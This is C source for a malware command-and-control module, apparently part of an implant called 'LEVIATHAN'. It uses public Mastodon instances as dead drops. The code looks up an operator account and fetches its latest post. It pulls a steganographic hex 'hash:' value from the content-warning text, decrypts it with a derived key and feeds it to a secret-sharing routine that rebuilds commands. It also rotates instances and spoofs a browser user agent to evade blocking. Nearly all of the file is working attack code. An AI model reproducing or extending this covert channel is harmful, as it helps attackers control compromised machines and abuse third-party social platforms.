/*
 * LEVIATHAN — MASTODON/FEDIVERSE C2 CHANNEL
 *
 * Uses federated Mastodon/Fediverse instances as C2 dead drops.
 * The Fediverse is decentralized — thousands of instances,
 * each with its own domain. No single point of failure.
 *
 * Why it works:
 *   - Federated = no central authority to ban the operator
 *   - Instance APIs are public and require no auth for public posts
 *   - Toots (posts) support content warnings, media, and text
 *   - Content warning text is a perfect steganographic carrier
 *   - Thousands of instances = infinite rotation
 *   - ActivityPub protocol is standardized and varied
 *
 * Instances (all clearnet HTTPS — these are public Fediverse nodes):
 *   - mastodon.social
 *   - fosstodon.org
 *   - infosec.exchange
 *   - hachyderm.io
 *   - mas.to
 *
 * Steganographic method: content warning (spoiler) text
 *   The operator posts a toot with a content warning like:
 *     "Thread about CVE-2024-XXXX. hash:a7f3b2c1..."
 *   The hex after "hash:" contains the SSS share.
 *   The content warning hides the toot behind a click —
 *   casual observers don't see it unless they expand.
 *
 * API: GET /api/v1/accounts/lookup?acct=USERNAME
 *      GET /api/v1/accounts/:id/statuses?limit=1
 */

#include "c2_puremath.h"
#include <ctype.h>
#include <wchar.h>

typedef struct {
    const wchar_t *host;
    const wchar_t *acct_path;  /* account lookup */
} MastoInstance;

static const MastoInstance masto_instances[] = {
    { L"mastodon.social",
      L"/api/v1/accounts/lookup?acct=leviathan_ops" },
    { L"fosstodon.org",
      L"/api/v1/accounts/lookup?acct=leviathan_ops" },
    { L"infosec.exchange",
      L"/api/v1/accounts/lookup?acct=leviathan_ops" },
    { L"hachyderm.io",
      L"/api/v1/accounts/lookup?acct=leviathan_ops" },
    { L"mas.to",
      L"/api/v1/accounts/lookup?acct=leviathan_ops" }
};
#define MASTO_COUNT (sizeof(masto_instances) / sizeof(masto_instances[0]))

/* ═══════ Hash Field Extraction (Fediverse variant) ═══════ */

static u32 extract_masto_hash(const u8 *data, u32 len, u8 *out, u32 out_max) {
    const char needle[] = "hash:";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 5 < len) {
        if (tolower(data[i]) == 'h' && tolower(data[i+1]) == 'a' &&
            tolower(data[i+2]) == 's' && tolower(data[i+3]) == 'h' &&
            data[i+4] == ':') {
            i += 5;

            while (i < len && (data[i] == ' ' || data[i] == '\t')) i++;

            u8 hi = 0;
            int have_hi = 0;
            while (i < len && out_pos < out_max) {
                u8 c = data[i];
                if (c == '"' || c == '<' || c == '\\' || c == '\n' ||
                    c == '\r' || c == ',' || c == '}') break;
                i++;

                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) { hi = val; have_hi = 1; }
                else { out[out_pos++] = (hi << 4) | val; have_hi = 0; }
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Mastodon Fetch ═══════ */

void c2_mastodon_fetch(void) {
    u32 inst_idx = (u32)(g_state.tick_count % MASTO_COUNT);
    const MastoInstance *inst = &masto_instances[inst_idx];

    /* Step 1: Lookup account → get user ID */
    u8 response1[2048];
    u32 resp1_len = pm_http_get(inst->host, inst->acct_path,
                                L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                response1, sizeof(response1));

    if (resp1_len == 0) return;

    /* Extract user ID from JSON: "id":"12345" */
    char user_id[32] = {0};
    const char idneedle[] = "\"id\":\"";
    for (u32 i = 0; i + 6 < resp1_len; i++) {
        if (memcmp(response1 + i, idneedle, 6) == 0) {
            u32 j = i + 6;
            u32 k = 0;
            while (j < resp1_len && response1[j] != '"' && k < 31) {
                user_id[k++] = response1[j++];
            }
            user_id[k] = 0;
            break;
        }
    }

    if (user_id[0] == 0) return;

    /* Step 2: Fetch latest status */
    wchar_t status_path[128];
    swprintf(status_path, 128, L"/api/v1/accounts/%hs/statuses?limit=1",
             user_id);

    u8 response2[C2_MAX_PAYLOAD];
    u32 resp2_len = pm_http_get(inst->host, status_path,
                                L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                response2, sizeof(response2));

    if (resp2_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_masto_hash(response2, resp2_len,
                                       raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_MASTODON;
    static const u8 masto_id = (u8)CH_MASTODON;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &masto_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_MASTODON, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
